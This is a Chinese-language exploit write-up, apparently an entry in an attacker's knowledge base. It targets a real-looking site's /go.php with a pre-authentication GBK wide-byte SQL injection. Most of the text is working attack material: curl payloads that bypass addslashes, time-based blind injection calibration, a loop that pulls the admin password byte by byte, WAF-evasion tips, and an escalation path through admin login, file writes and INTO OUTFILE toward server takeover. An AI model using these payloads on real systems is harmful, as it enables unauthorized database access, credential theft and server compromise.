# go.php 预认证 GBK 宽字节 SQL 注入（报错回显 + 时间盲注）

## 一句话原理
`/go.php` 未鉴权就把两个 GET 参数直接拼进 SQL：

```sql
SELECT `tjid` FROM `cn_admin` WHERE `username` = '<user>' and `tjid` = '<uid>' LIMIT 1
-- kauser 分支同理，表为 cn_guan、列为 kauser
```

输入只过 `addslashes()`，而 MySQL 连接字符集是 **GBK**，于是 `%bf%27`
中的 `0xbf` 与 addslashes 补的 `\`(0x5c) 被 GBK 解码成一个双字节汉字，
`0x27` 落单成为真正的单引号 —— 经典宽字节注入。报错分支把整条 SQL
回显出来，时间盲注可执行任意 SQL。

## 前置条件
1. **无需任何认证 / 凭据 / Cookie**（带不带 PHPSESSID 都一样）。
2. PHP `display_errors=On`：SQL 报错正文（`Invalid query：...`）直接写进响应体。
3. 数据库连接字符集为 GBK（页面上 `charset=gbk` 或报错中文按 GBK 解码正常）。
4. **用真实主机名 URL 访问**，不要用「裸 IP + Host 头」——宝塔默认 vhost 会落到别的站，打不出这条。
5. 同一 docroot 下多子域均命中（本次为 w1/d1/g1 三子域，"Warning 路径" 显示同一 `/www/wwwroot/<站点>`）。

## 复现

### 0. 基线：确认参数归属与整条 SQL 回显
```bash
curl -sS -i --noproxy '*' \
  'http://TARGET/go.php?user=admin&uid=%E5%A1%A1x'
```
```text
HTTP/1.1 200 OK
Invalid query：SELECT `tjid`  FROM `cn_admin` WHERE `username` = 'admin' and  `tjid` = '塡x' LIMIT 1
```
→ `user` 进 `cn_admin.username`，`uid` 进 `tjid`，未过滤直接拼接。

### 1. 判字符集与转义：宽字节 vs 普通引号（差分是核心判据）
```bash
# 宽字节：0xbf 吞掉 addslashes 的反斜杠，0x27 闭合字符串 → 语法错
curl -sS --noproxy '*' 'http://TARGET/go.php?user=admin&uid=%bf%27%29--%20'
# 105B：Invalid query：... `tjid` = '�\')-- ' LIMIT 1
#                       ^^^^^^^^^ 反斜杠前是 0xbf 被解成汉字，引号已闭合

# 阴性对照：普通单引号被 addslashes 转义，字符串仍合法
curl -sS --noproxy '*' 'http://TARGET/go.php?user=admin&uid=%27%29--%20'
# 5B：ERROR   （无 SQL 回显）
```
两条差异即证明转义被绕过，而不是「参数里有报错就是注入」。

### 2. 时间盲注标定（证明能执行任意 SQL，而不只是让字符串闭合）
```bash
for p in 0 3 6; do
  curl -sS -o /dev/null -w "SLEEP($p)=%{time_total}s\n" --noproxy '*' \
    "http://TARGET/go.php?user=admin&uid=%bf%27%20OR%20SLEEP($p)--%20"
done
```
实测阶梯（同一台、紧邻请求）：

| 载荷 | time_total |
|---|---|
| `SLEEP(0)` | 0.268s |
| `SLEEP(3)` | 6.206s |
| `SLEEP(6)` | 12.202s |
| 普通引号 `' OR SLEEP(3)` | 0.211s（无延时） |

线性对应 ⇒ `OR` 后表达式被真正执行。注意延时 ≈ 基线 + 2×N（页面自身的响应构成，
判断时看相对差值，不要卡死绝对值）。

### 3. 逐字节取数模板
```bash
# 取 cn_admin 第一行 password 的第 i 个字符是否 = ASCII 97 ('a')
# 用 ASCII() 比较，避免在 payload 里再写引号
for i in $(seq 1 32); do
  t=$(curl -sS -o /dev/null -w '%{time_total}' --noproxy '*' \
    "http://TARGET/go.php?user=admin&uid=%bf%27%20OR%20IF(ASCII(SUBSTRING((SELECT%20password%20FROM%20cn_admin%20LIMIT%200,1),$i,1))=97,SLEEP(3),0)--%20")
  echo -n "$i:$t "
done; echo
# 延时 >3s ⇒ 命中；对 32..126 轮询 ASCII 值即还原整串
```
把 `user=admin` 换成 `kauser=<已知代理名>`、表改 `cn_guan`、字段改对应的
`password`，即可取代理账号表。`--%20` 收尾用于吃掉原句 `LIMIT 1`。

> 只用时间盲注即可，注意控制频率（单线程 + 每请求间隔），避免把目标打挂或触发 CC 防护。

## 判据
同时满足以下 3 条才算成立：
1. 基线响应回显整条 SQL，且 `user`/`uid` 的值出现在对应位置（证明拼接点）。
2. `%bf%27` 闭合成功（SQL 回显里反斜杠被 0xbf 吞掉 / 出现语法错），
   而 `%27` 被 addslashes 转义（仅 `ERROR`）——**必须做这个阴性对照**。
3. `OR SLEEP(n)` 延时随 n 线性变化，普通引号版本无延时。

## 失败时的常见原因
- **`%bf%27` 不闭合**：数据库不是 GBK（先看页面 `charset` 与报错中文是否乱码），
  或代码已改参数化/`mysqli_real_escape_string` 配正确字符集（这时宽字节失效）。
- **200 但无 `Invalid query：`**：`display_errors=Off`；转纯时间盲注（第 2/3 步仍可用）。
- **403 / `1200` / 正文「网站防火墙」**：WAF 拦了 `SLEEP`/关键字，不等于无注入。
  换 `/**/` 拆散、混合大小写、或换编码（参考知识库 #263、#259）；注意本目标此接口
  对 `%bf%27` 与 `SLEEP` **未**触发拦截，是干净命中。
- **`SLEEP` 无延时**：目标不是 MySQL，或函数被禁用/被 WAF 改写；改用布尔/报错差分。
- **页面与预期不符 / 打到别的站**：用了 IP+Host，落到宝塔默认 vhost；必须用真实子域。
- **多子域只有部分命中**：确认 docroot 是否真的相同（用 Warning 路径或报错里的绝对路径对比）。

## 影响与升级方向
- 直读 `cn_admin`（后台管理员表）与 `cn_guan`（代理表）的账号/口令 →
  对应硬指标「③ 后台权限」；同一注入点亦可读任意库表，对应「②资金级数据 / ⑤数据库读写」。
- 拿到管理员口令后走后台登录 → 上传/写文件 → 「④ 服务器权限」。
- MySQL 权限允许时，可尝试 `LOAD_FILE` / `INTO OUTFILE`（先探 `secure_file_priv`、
  绝对路径已由 display_errors 泄露）。

## 交叉参考
- 同类站群被 WAF 整拦的判据（含 GBK 载荷全 403 的反面案例）：知识库 #263 / #259。
- 同目标其它面：`index.php` 的 sid 跳过校验（#585）、数组型参数 Warning 泄露路径（#535）。
